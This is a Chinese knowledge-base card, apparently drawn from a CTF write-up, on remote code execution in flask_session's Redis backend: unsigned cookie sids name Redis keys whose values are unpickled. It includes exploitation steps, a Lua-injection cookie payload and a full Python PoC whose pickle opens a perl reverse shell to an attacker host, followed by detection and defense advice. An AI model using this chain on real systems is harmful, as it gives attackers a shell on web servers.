---
id: web-python-deserialization-flask-session-redis-pickle-serializer-cookie-sid-rce
title: flask_session Redis 后端 session 值 pickle.loads：session cookie 的 sid 直接当 Redis 键后缀（默认不验签），任意写入该键（如 Lua 注入）的 pickle 即触发反序列化 RCE
type: scenario
domain: web
path: web/python/deserialization
technique: flask-session-redis-pickle-serializer-cookie-sid-rce
tags:
- python
- flask
- flask-session
- redis
- pickle
- deserialization
- session
- rce
- source-audit
- web
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1449
  verified_at: '2026-12-21T02:05:49+08:00'
  notes: 已对照原文及全部 8 张截图核对：flask_session/sessions.py RedisSessionInterface serializer=pickle、open_session 取 cookie sid 拼 key_prefix 后 serializer.loads、同文 Lua 注入写 session 键（urlDecode 处理 Lua 无 \x 转义，图07）、装饰器顺序导致 refresh_session 未授权、exp.py 的 __reduce__ os.system(perl 反弹) 与图08 回连 /readflag 均一致；卡内目标地址/会话名/前缀/凭据均以占位符脱敏，未出现比赛名/题名/作者名/flag 值；原文 2 份重复场景草稿按 dedup merge 并 reject 到 ingest/rejected/drafts（20261221-010058 与 20261221-010059），与 2195 已建的 Redis Lua、装饰器顺序两卡同场景合并合理；dedup 除自身外 top 候选为 Django 缓存 session + SSRF gopher（0.8875）、lykops Redis 用户信息缓存（0.9097）、Flask 登录 token pickle（0.9013）等，框架/写入原语/触发不同，--force 与 dedup_review 成立；原文未给 flask_session/Flask 版本区间，未设 affected_versions；未本地复跑。
url: /docs/web/python/deserialization/web-python-deserialization-flask-session-redis-pickle-serializer-cookie-sid-rce/
draft: false
kb_aliases:
- flask_session Redis pickle
- RedisSessionInterface pickle.loads
- flask-session 反序列化 RCE
- session cookie sid 当 Redis 键
- serializer = pickle
- flask_session 服务端会话投毒
---

## 一句话结论

应用用 flask_session（Flask-Session）把服务端 session 存在 Redis 时，`RedisSessionInterface` 的 `serializer = pickle`：`open_session` 直接拿客户端 cookie 的 sid 拼成 Redis 键 `SESSION_KEY_PREFIX + sid` 取值并 `pickle.loads(val)`（该部署未开启 `SESSION_USE_SIGNER`，不验签）。因此只要有一个能往指定 Redis 键写字节的原语（同文为 f-string Lua 注入），把 `__reduce__` 恶意 pickle 写进 `<prefix><sid>`，再带 `Cookie: <session_cookie>=<sid>` 访问任意页面，即可在 Web 进程触发 pickle 反序列化 RCE。

## 原理

- **flask_session 的 Redis 会话后端**（`flask_session/sessions.py` 的 `RedisSessionInterface`）：

  ```python
  class RedisSessionInterface(SessionInterface):
      ...
      serializer = pickle
      ...
      def open_session(self, app, request):
          sid = request.cookies.get(app.session_cookie_name)
          ...
          val = self.redis.get(self.key_prefix + sid)
          if val is not None:
              try:
                  data = self.serializer.loads(val)
                  return self.session_class(data, sid=sid)
              except:
                  return self.session_class(sid=sid, permanent=self.permanent)
          return self.session_class(sid=sid, permanent=self.permanent)
  ```

- **cookie 的 sid 就是 Redis 键后缀**：`sid = request.cookies.get(app.session_cookie_name)`，`val = self.redis.get(self.key_prefix + sid)`。未配置 `SESSION_USE_SIGNER=True` 时不走 itsdangerous 验签，客户端可把 cookie 值改成任意字符串——攻击者能自选 `sid`，读的就是 `<SESSION_KEY_PREFIX><sid>`。
- **Redis 里的值是 pickle**：`serializer = pickle`，`self.serializer.loads(val)` 即 `pickle.loads`；反序列化时执行 `__reduce__` 返回的可调用对象。`class exp: def __reduce__(self): return (os.system, (cmd,))`，`pickle.dumps([exp()])` 即一段可执行命令的 session 值。
- **需要「写 Redis」原语**：只有 `val is not None` 且内容是恶意 pickle 才走到 loads。同文的写入口是另一个漏洞：管理接口用 f-string 把 `flask.session.sid` 拼进 Redis Lua 脚本（`rds.eval(rf'''...''')`），且该路由的 `@login_required` 写在 `@blueprint.route` 之上未受鉴权保护。
- **写入口的细节（Lua 注入侧）**：
  - `refresh_session()` 里 `sessionid = flask.session.sid`，模板是 `local inputs = {{ "{prefix}{sessionid}" }}`——`flask.session.sid` 就是 cookie 里传入的 sid 串。在 cookie 值里用 `"` 闭合 Lua 字符串后追加语句：`... local function urlDecode(s) ... end redis.call("set","<prefix><sid>",urlDecode("<urlencoded pickle>")) inputs = { "<prefix><sid>" } --`。
  - 脚本 set 之后还有 `local sessions = redis.call("keys", "{prefix}*")` 并对不在 `inputs` 里的 session 执行 `redis.call("del", sid)`；注入代码把 `inputs` 重赋值为只含新键、并用 `--` 注释掉模板该行剩余的 `" }`，于是刚写入的恶意 session 不会被删（其余 session 被清空），脚本语法也保持合法。
  - Lua 5.1 不支持 `\xNN` 十六进制转义（`\ddd` 是十进制），所以 pickle 字节先 URL 编码传入，Lua 侧用 `urlDecode` 还原：`s=string.gsub(s,'%%(%x%x)',function(h) return string.char(tonumber(h, 16)) end)`，再 `redis.call("set",...)`。
  - 注入串放进 `Cookie: <name>="..."` 的引号值里时，内部 `"` 写成 `\"`（Cookie 引号值语法），Cookie 解析后还原成 `"` 进入 Lua。
- **触发**：带 `Cookie: <session_cookie>=<sid>` 访问任意路由（如 GET /login/），`open_session` 从 Redis 取到 `<prefix><sid>` 的 pickle 并 `pickle.loads` → `os.system(cmd)` 执行。原文用 perl 一行 Socket 反弹 shell（bash `/dev/tcp` 在该服务器上反弹失败，换 perl 成功）。

## 触发条件

- 应用使用 flask_session（Flask-Session 扩展）且 `SESSION_TYPE=redis`（`RedisSessionInterface`，`serializer = pickle`），session cookie 里是服务端会话的 sid。
- 该部署未启用 `SESSION_USE_SIGNER`（默认 False），客户端可自选任意 sid 字符串。
- 存在可向 `<SESSION_KEY_PREFIX><sid>` 写入攻击者可控字节的原语：如 Lua 注入、Redis 未授权/弱口令、SSRF/CRLF 写 Redis 等。
- 攻击者知道 `SESSION_COOKIE_NAME` 与 `SESSION_KEY_PREFIX`（通常可从源码/默认值得到）。

## 利用步骤

1. 确认目标用 flask_session 的 Redis 后端：session cookie 值是不带 `.` 前缀的短随机串（而非 Flask 默认 `.eJ...` 签名 JSON）；源码中 `SESSION_TYPE='redis'`、`SESSION_COOKIE_NAME`、`SESSION_KEY_PREFIX` 可确认。
2. 选定自造 sid（如 `qaq`），构造 pickle：`class exp(object): def __reduce__(self): return (os.system, ("<cmd>",))`；`payload = urlencode(pickle.dumps([exp()]))`。
3. 用写原语把 pickle 字节写到 `<prefix><sid>`。以 f-string Lua 注入为例：把注入串当 session cookie 值发送，触发 `rds.eval` 所在接口（如 `POST /admin/system/refresh_session/`，`submit=1`，带同一 session 的 CSRF token），令 Lua 执行 `redis.call("set","<prefix><sid>",urlDecode("<payload>"))`，并重设 `inputs` 防 del、`--` 注释行尾。
4. 带 `Cookie: <session_cookie>=<sid>` 访问任意页面（GET /login/ 即可）：`open_session` → `redis.get(key_prefix+sid)` → `pickle.loads` → 命令执行（反弹 shell 进容器/主机，执行 readflag 等）。
5. 若 `os.system` 的反弹命令受环境限制（如 bash /dev/tcp 不通），换 perl/python/nc 等可用解释器或直接外带文件。

## PoC

```python
# -*- coding:utf-8 -*-
import os, re, pickle
import requests as req
from urllib.parse import quote as urlencode

URL = "http://<target>:5000/"
SESSION_COOKIE = "<session_cookie_name>"   # 如 flask-session 默认 session，或应用自定义
PREFIX = "<SESSION_KEY_PREFIX>"            # 如 flask-session: 或应用自定义（可从源码读）
listen_ip, listen_port = "your_vps_ip", 7979

class exp(object):
    def __reduce__(self):
        s = "perl -e 'use Socket;$i=\"%s\";$p=%d;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'" % (listen_ip, listen_port)
        return (os.system, (s,))

if __name__ == '__main__':
    payload = urlencode(pickle.dumps([exp()]))
    # 注入 Lua：闭合 local inputs 字符串；定义 urlDecode；set 恶意 pickle；重设 inputs 防 del；-- 注释模板行尾
    sid = '\\" } local function urlDecode(s) s=string.gsub(s,\'%%(%x%x)\',function(h) return string.char(tonumber(h, 16)) end) return s end ' + \
          'redis.call(\\"set\\",\\"%sqaq\\",urlDecode(\\"%s\\")) inputs = { \\"%sqaq\\" } --' % (PREFIX, payload, PREFIX)
    headers = {"Content-Type": "application/x-www-form-urlencoded",
               "Cookie": '%s="%s"' % (SESSION_COOKIE, sid)}
    # 1) 带注入 sid 的 cookie 访问，拿同 session 的 csrf_token
    res = req.get(URL + 'login/', headers=headers)
    if res.status_code == 200:
        r = re.findall(r'csrf_token" type="hidden" value="(.*?)">', res.content.decode('utf-8'))
        if r:
            # 2) 触发 Lua 注入：向 <prefix>qaq 写入恶意 pickle
            headers['X-CSRFToken'] = r[0]
            req.post(URL + 'admin/system/refresh_session/', data={'submit': '1'}, headers=headers)
            # 3) 用 sid=qaq 的 cookie 触发 pickle.loads
            req.get(URL + 'login/', headers={'Cookie': '%s=qaq' % SESSION_COOKIE})
```

```text
# 注入后 Lua 首行等价于（-- 注释掉模板剩余的 " }）：
local inputs = { "<prefix>" } local function urlDecode(s) s=string.gsub(s,'%%(%x%x)',function(h) return string.char(tonumber(h, 16)) end) return s end redis.call("set","<prefix>qaq",urlDecode("<urlencoded pickle>")) inputs = { "<prefix>qaq" } --
# 后续模板行仍执行：keys("<prefix>*") 后对不在 inputs 的 sid 执行 del（inputs 已被重设为只含 <prefix>qaq，恶意 session 保留）
```

## 变体与关联

- 同文前置卡：[[web-python-framework-redis-lua-fstring-session-cookie-injection]]（f-string 把 cookie 的 session id 拼进 Redis Lua → 任意写 session 键）、[[web-python-framework-flask-login-required-decorator-order-inert]]（`@login_required` 写在 `@blueprint.route` 之上，refresh_session 未授权可达）。
- 同类「会话存储 pickle 反序列化」：[[web-python-deserialization-django-redis-session-gopher-pickle-rce]]（Django 缓存 session + SSRF gopher 写 Redis）、[[web-python-deserialization-redis-userinfo-cache-pickle-login-rce]]（Redis 缓存用户信息 pickle.loads）、[[web-python-framework-flask-avatar-url-file-read-redis-crlf-pickle-root-rpc]]（Flask+Redis CRLF 写 pickle，反序列化点是自定义 RestrictedUnpickler）。
- 变体：写入原语可换成未授权/弱口令 Redis 直连、SSRF gopher、CRLF inline 协议等；只要能把字节写进 `<prefix><sid>`。
- 变体：flask_session 的其它服务端后端（filesystem/memcached 等）同样按 serializer 配置，设为 pickle 时同理。
- 边界：开启 `SESSION_USE_SIGNER=True` 时 sid 需通过 itsdangerous 验签（无 secret_key 不能随意造 sid，但拿到任意合法签名 sid 仍可定向写该键）；应用自定义非 pickle serializer（如 JSON）则无此反序列化面；`open_session` 的 `try/except` 只吞反序列化异常，`__reduce__` 在 loads 期间已执行。

## 检测与防御

- **不要用 pickle 存 session**：flask_session 改用 JSON 序列化器；`SESSION_USE_SIGNER=True` 给 sid 加签名。
- **堵住写入口**：Redis Lua 用 KEYS/ARGV 传参、不拼接外部值；Redis 加 ACL/密码并 bind 内网；session id 做格式校验。
- **检测**：session cookie 中出现引号、`redis.call`、`urlDecode`、`string.char` 等 Lua 片段；Redis 键 `<prefix>*` 出现非应用生成的值或 `\x80\x04`（pickle 协议头）字节；审计 `rds.eval(`/`register_script(` 旁的 f-string。
- **纵深**：Flask debug 模式与后端端口（如 5000）不要直接暴露；不在 `app.debug` 分支里注册管理路由。
